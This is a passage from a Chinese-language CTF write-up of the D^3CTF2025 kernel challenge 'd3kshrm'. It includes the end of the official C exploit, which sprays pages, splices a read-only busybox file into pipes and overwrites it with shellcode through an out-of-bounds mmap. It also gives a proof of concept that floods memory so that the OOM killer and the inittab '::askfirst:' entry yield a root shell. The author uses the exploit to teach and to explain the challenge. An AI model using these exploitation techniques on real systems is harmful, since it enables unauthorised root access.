            err_exit("FAILED to spray D3KSHRM shared memory.\n");
        }
    }

    log_info("[*] Expanding pipe_buffer...");

    free_page(PAGE8_SPRAY_NR / 2);
    destroy_pgv_socket(PAGE8_SPRAY_NR / 2);

    if (expand_pipe(pipe_fd1, 0x1000 * 64) < 0) {
        perror(ERROR_MSG("Failed to expand pipe_buffer"));
        err_exit("FAILED to expand first part of pipes.\n");
    }

    log_info("[*] Expanding pipe_buffer...");

    free_page((PAGE8_SPRAY_NR / 2) + 2);
    destroy_pgv_socket((PAGE8_SPRAY_NR / 2) + 2);

    if (expand_pipe(pipe_fd2, 0x1000 * 64) < 0) {
        perror(ERROR_MSG("Failed to expand pipe_buffer"));
        err_exit("FAILED to expand second part of pipes.\n");
    }

    log_info("[*] Splicing victim file into pipe group...");

    if (splice_pipe(pipe_fd1, victim_fd) < 0) {
        perror(ERROR_MSG("Failed to splice target fd"));
        err_exit("FAILED to splice victim file into pipe_fd1 group.\n");
    }

    if (splice_pipe(pipe_fd2, victim_fd) < 0) {
        perror(ERROR_MSG("Failed to splice target fd"));
        err_exit("FAILED to splice victim file into pipe_fd2 group.\n");
    }

    log_info("[*] Doing mmap and mremap...");

    for (int i = D3KSHRM_SLUB_OBJ_NR; i < D3KSHRM_SPRAY_NR; i++) {
        if (d3kshrm_select(d3kshrm_fd[i], d3kshrm_idx[i]) < 0) {
            perror(ERROR_MSG("Failed to select D3KSHRM shared memory"));
            err_exit("FAILED to select D3KSHRM shared memory.\n");
        }

        oob_buf[i] = mmap(
            NULL,
            0x1000 * PBF_SZ_PAGE_NR,
            PROT_READ | PROT_WRITE,
            MAP_FILE | MAP_SHARED,
            d3kshrm_fd[i],
            0
        );
        if (oob_buf[i] == MAP_FAILED) {
            perror(ERROR_MSG("Failed to map chal_fd"));
            err_exit("FAILED to mmap chal_fd.\n");
        }

        oob_buf[i] = mremap(
            oob_buf[i],
            0x1000 * PBF_SZ_PAGE_NR,
            0x1000 * (PBF_SZ_PAGE_NR + 1),
            MREMAP_MAYMOVE
        );
        if (oob_buf[i] == MAP_FAILED) {
            perror(ERROR_MSG("Failed to mremap oob_buf area"));
            err_exit("FAILED to mremap chal's mmap area.\n");
        }
    }

    log_info("[*] Checking for oob mapping...");

    victim_buf = NULL;
    for (int i = D3KSHRM_SLUB_OBJ_NR; i < D3KSHRM_SPRAY_NR; i++) {
        /* Examine ELF header to see whether we hit the busybox */
        if (*(size_t*) &oob_buf[i][0x1000*PBF_SZ_PAGE_NR] == 0x3010102464c457f){
            victim_buf = (void*) &oob_buf[i][0x1000*PBF_SZ_PAGE_NR];
            break;
        }
    }

    if (!victim_buf) {
        err_exit("FAILED to oob mmap pages in pipe!");
    }

    log_info("[*] Abusing OOB mmap to overwrite read-only file...");
    memcpy(victim_buf, shellcode, sizeof(shellcode));

    log_success("[+] Just enjoy :)");
}

void banner(void)
{
    puts(SUCCESS_MSG("-------- D^3CTF2025::Pwn - d3kshrm --------") "\n"
    INFO_MSG("--------    Official Exploitation   --------\n")
    INFO_MSG("--------      Author: ")"arttnba3"INFO_MSG("      --------") "\n"
    SUCCESS_MSG("-------- Local Privilege Escalation --------\n"));
}

int main(int argc, char **argv, char **envp)
{
    banner();
    exploit();
    return 0;
}
```

## Unintended Solution

非常抱歉我并未将文件系统配置好，从而导致了非预期解的出现，在开始讲解之前我要感谢最初发现这个问题的来自 [W&M](https://wm-team.cn/) 的 [Qanux](https://9anux.org/2025/06/02/d3kshrm/) 选手，说实话，这个漏洞的出现是我将文件系统配置得太常规了

一个最小化的能够 **在不使用题目模块** 的情况下 **稳定** 触发非预期解的概念验证函数如下 （ `prepare_pgv_system()` 和 `alloc_page()` 等函数参见前面的 `exp.c` ）：

```c
void unintended_exploit(void)
{
    int errno;
    prepare_pgv_system();

    for (int i = 0; i < 1000; i++) {
        if ((errno = create_pgv_socket(i)) < 0) {
            printf(ERROR_MSG("[x] Failed to allocate socket: ") "%d\n", i);
            err_exit("FAILED to allocate socket!");
        }

        if ((errno = alloc_page(i, 0x1000 * 64, 64)) < 0) {
            printf(ERROR_MSG("[x] Failed to alloc pages on socket: ")"%d\n", i);
            err_exit("FAILED to allocate pages!");
        }

        printf("[*] No.%d times\n", i);
        fflush(stdout);
    }

    puts("Done!?");
}
```

当我们执行这一概念验证时，我们注意到我们的进程突然停止了，随后我们没有原因地得到了一个 root shell：

![](./images/02.webp)

**为什么？** 为了弄清楚在这个过程当中所发生的，让我们简单看看这个 poc，其只是简单地通过 packet socket 的 `setsockopt()` 系统调用 **进行了内存分配** ，我们都知道当一个进程分配并占用了大量内存的情况下，系统会没有足够的空闲内存可用，因此 [OOM Killer](https://www.kernel.org/doc/gorman/html/understand/understand016.html) 会被唤醒以杀死进程来回收内存

哪个进程会被杀掉？我们都知道在这个环境中用户态只有少数几个进程，因此被杀者只会从 `rcS` 、 `sh` 、`exploit` 当中产生，但是谁是那个不幸者呢？好吧， [OOM Killer](https://www.kernel.org/doc/gorman/html/understand/understand016.html) 通过包括资源占用的多种因素来确定受害者，而我们可以通过 `/proc/[pid]/oom_score` 来判断，分数越高越容易被杀，一个简单的测试结果如下（使用一个简单的 C 函数读取）：

![](./images/03.webp)

我们可以看到 `rcS` 与 `sh` 有着同样的 OOM 分数，其中之一会成为那个不幸者，因为我们的 `exploit` 的分数更低，而由于 `rcS` 是 root 权限运行而 `sh` 不是，似乎杀掉 `sh` 是有意义的？答案是 **是，但不仅仅是是** ，让我们看看真正发生了什么：

![](./images/04.webp)

**他们全都被杀掉来回收内存了！** 但是，为什么？一个非常重要的原因便是在杀掉一个特定进程之后，仍有可能仍旧没有足够的空闲内存能够满足分配请求，这可能是由于异步的内存回收、内存碎片等原因，更重要的是 *我们仍在继续进行内存分配* ，因此 OOM killer 会被多次唤醒（甚至在一次分配过程当中），按分数与权限依次杀掉 `sh` 与 `rcS` ，并最终杀掉 `exploit`

**若是所有这些进程都被杀掉会发生什么？** 由于 `ttyS0` 此时被闲置，`init` 将重新取得控制权并检测到其是闲置的，注意到我们的初始系统使用的是 `busybox-init` ，因为我们可以看到 `/sbin/init` 是 `busybox` 的一个符号链接， `busybox-init` 将会使用 `/etc/inittab` 作为其配置，让我们看看笔者在很久之前都参照 [official example from the busybox](https://git.busybox.net/busybox/tree/examples/inittab?h=1_37_stable) 写了点什么东西：

```asciidoc
::sysinit:/etc/init.d/rcS
::askfirst:/bin/ash
::ctrlaltdel:/sbin/reboot
::shutdown:/sbin/swapoff -a
::shutdown:/bin/umount -a -r
::restart:/sbin/init
```

让我们看看值为 `/bin/ash` 的 `::askfirst:` 项，这是什么意思且在什么时候会被执行？ **当 TTY 上没有进程运行时，由该选项指定的进程会被 /sbin/init 以 root 权限启动** （就像 [getty](https://en.wikipedia.org/wiki/Getty_(software)) ）

现在我们知道为什么我们能够获得一个 root shell 了：在初始化时 `/etc/init.d/rcS` 运行在 `ttyS0` 上并 spawn 了一个用户态 shell 供我们交互，当我们在内核空间进行无限制的内存分配并占用几乎所有的空闲内存时， [OOM Killer](https://www.kernel.org/doc/gorman/html/understand/understand016.html) 会被唤醒并杀掉这些用户态进程，由于此时没有进程在 `ttyS0` 上运行， **由 ::askfirst: 选项指定的 /bin/ash 将会被执行，给了我们一个 root shell**

这也是来自 [W&M](https://wm-team.cn/) 的 [Qanux](https://9anux.org/2025/06/02/d3kshrm/) 选手在比赛中如何巧合地解出 `d3kshrm` 的：他只是使用 `d3kshrm.ko` 的功能进行了内存利用，而由于我的错误配置与错误设计，题目预计的可分配内存比虚拟机的内存大得多，因此 OOM killer 被多次唤醒并杀掉了 `init` 以外的所有用户态进程，在这之后 `ttyS0` 被闲置因此 `busybox-init` 启动了一个 root shell

那么现在又来了另一个问题： **我们是否能够直接在用户空间进行内存分配，而非利用内核的内存分配 API？** 答案是 **否定的** ，一个非常重要的原因是如果我们的进程直接分配了大量的内存（例如进行大量的 `malloc()` 来扩展堆段）， **我们的 OOM score 将会同步快速增长，且我们的 exploit 进程往往会是第一个被杀掉的** ，由于我们被杀掉了，内存分配停止了，因此内核不再需要唤醒 OOM Killer 来杀掉其他内存

在我在比赛过程中得到选手的反馈图片时，我非常迅速地就意识到这必定是 OOM Killer 引起的，但我没有预计到的是包括 `rcS` 在内的所有进程都被杀掉了，因为这在我以往出过的 CTF 题目中都没有出现过，我原本的预期是 kernel 将会由于 OOM 而 panic，但结果告诉我 kernel 并不总是 panic （哈哈，kernel 也怕死吗？），据选手所言其给出的非预期解的成功率是至少 `30%` ，但我写的 POC 的成功率超过 `99%` ，我认为主要原因是使用的 API 不同，由于 `packet_set_ring()` 使用 `vzalloc_nprof()` ，其并不向内核请求物理连续的内存区段（而仅是虚拟地址连续），这意味着内存分配可以被从一个高阶分割为数个低阶，但 `d3kshrm.ko` 中的函数直接调用了 `alloc_pages()` 来分配高阶内存，因此内核会更容易 panic 因为我们或许无法回收所需的连续的高阶物理内存

我最终如何修复这个漏洞？我创建了该题目的一个复仇版本，仅修改了 `/etc/inittab` 的 `::askfirst:` 从 `/bin/ash` 变为 `/sbin/poweroff` 来临时修复这个非预期漏洞，但我认为将其变为 `login` 或许是更好的选择？无论如何这教导了我一堂课： **一个完美的环境并不总是最适合的** ，且我应当 **检查环境当中的每样事物**

## What’s more…

本题的介绍来自于我非常喜欢的一个由 [Halo Top 设计的广告](https://www.youtube.com/watch?v=0Kio3t3nXJo) ，尽管这个视频或许只是为了乐趣而创造的，但这也给了我一些言语无法表达的特别感受，因此我选择其作为题目描述的基础并修改了一部分以给你们一些无意义的句子，就像 flag 所言：）

我创造这个题目的最初的灵感来自于 [CVE-2023-2008](https://github.com/arttnba3/Linux-kernel-exploitation/tree/main/CVE/CVE-2023-2008) ，其同样是一个 OOB 内存映射的漏洞，因此实话实说这个题目并不如我所预期的那样有难度且有创造性，非常抱歉我虽然一直想给你们展示一些炫酷的东西但这一次并没有展示足够库的玩意

另一个我选择修改现有漏洞的原因是 *我确实没有太多时间来完成这些题目* ，由于我已经从本科毕业了，我并没有太关注于我的后辈们今年准备 D^3CTF 的情况，直到 **比赛开始的大概 10 天前** 才知道今年几乎还没有 pwn 题，因此我不得不在脑子里几乎没有什么新的研究成果的情况下冲刺准备今年的 Pwn 题以确保比赛能像往年一样正常举办， **非常抱歉今年笔者未能带来和 2023 年的 d3kcache 一样炫酷的玩意**

而如果你足够注意这个内核模块，你会注意到我在计算 `vm_area` 的引用计数上写了另一个非预期漏洞： **我忘了写 vm_open() 以添加引用计数，但仍记得写 vm_close() 以减少引用计数！** 这迷惑了不少选手并让他们浪费了很多时间尝试利用这个漏洞，因为实际上其并不好利用，因为页面很难被同时用作用户映射页面与 SLUB 页面（但如果你足够感兴趣，或许你可以看看 [CVE-2024-0582](https://github.com/arttnba3/Linux-kernel-exploitation/tree/main/CVE/CVE-2024-0582) ，其情况与之相似，但我不确定这对 `d3kshrm` 是否同样有用，所以祝你好运），我非常抱歉因为这道题出得太赶了我没有仔细检查

从整场比赛而言，仅有来自 [MNGA](https://ctftime.org/team/19208/) 战队的 `Tplus` 选手成功以预期解法解出了这道题，**让我们祝贺这位唯一在比赛期间以预期解解出这道题的选手！** 而来自 [W&M](https://wm-team.cn/) 的 [Qanux](https://9anux.org/2025/06/02/d3kshrm/) 选手在比赛结束后也同样以预期解法解出了这道题目（因为他没想到还有个 `-revenge` 版本从而在用非预期解得分后便出去吃大餐了），无论如何我认为我们都应当为他们鼓掌与庆贺

另一个有趣的点是你们或许会忽视 **在 kmem_cache 被创建时便会分配一份新的 SLUB 页面** ，这意味着我们的堆风水应当关注于 **下一个新分配的 SLUB 页面** ，我认为这是 `Tplus` 选手与 `Qanux` 选手所自行编写的预期解法的成功率较低的缘故：他们关注于第一份 SLUB，而我的官方解法关注于第二份 SLUB，因此我的成功利用页级堆风水的概率超过 `80%` 且在打远程时无需爆破

尽管关于 Linux kernel exploitation 笔者还有很多想说的话，但似乎写到这里的时候文章已经太长了，那么就让我们就此打住吧，无论如何我要感谢每一位参加了这个 CTF 并尝试进行解题的选手，无论你们是否获得了 flag
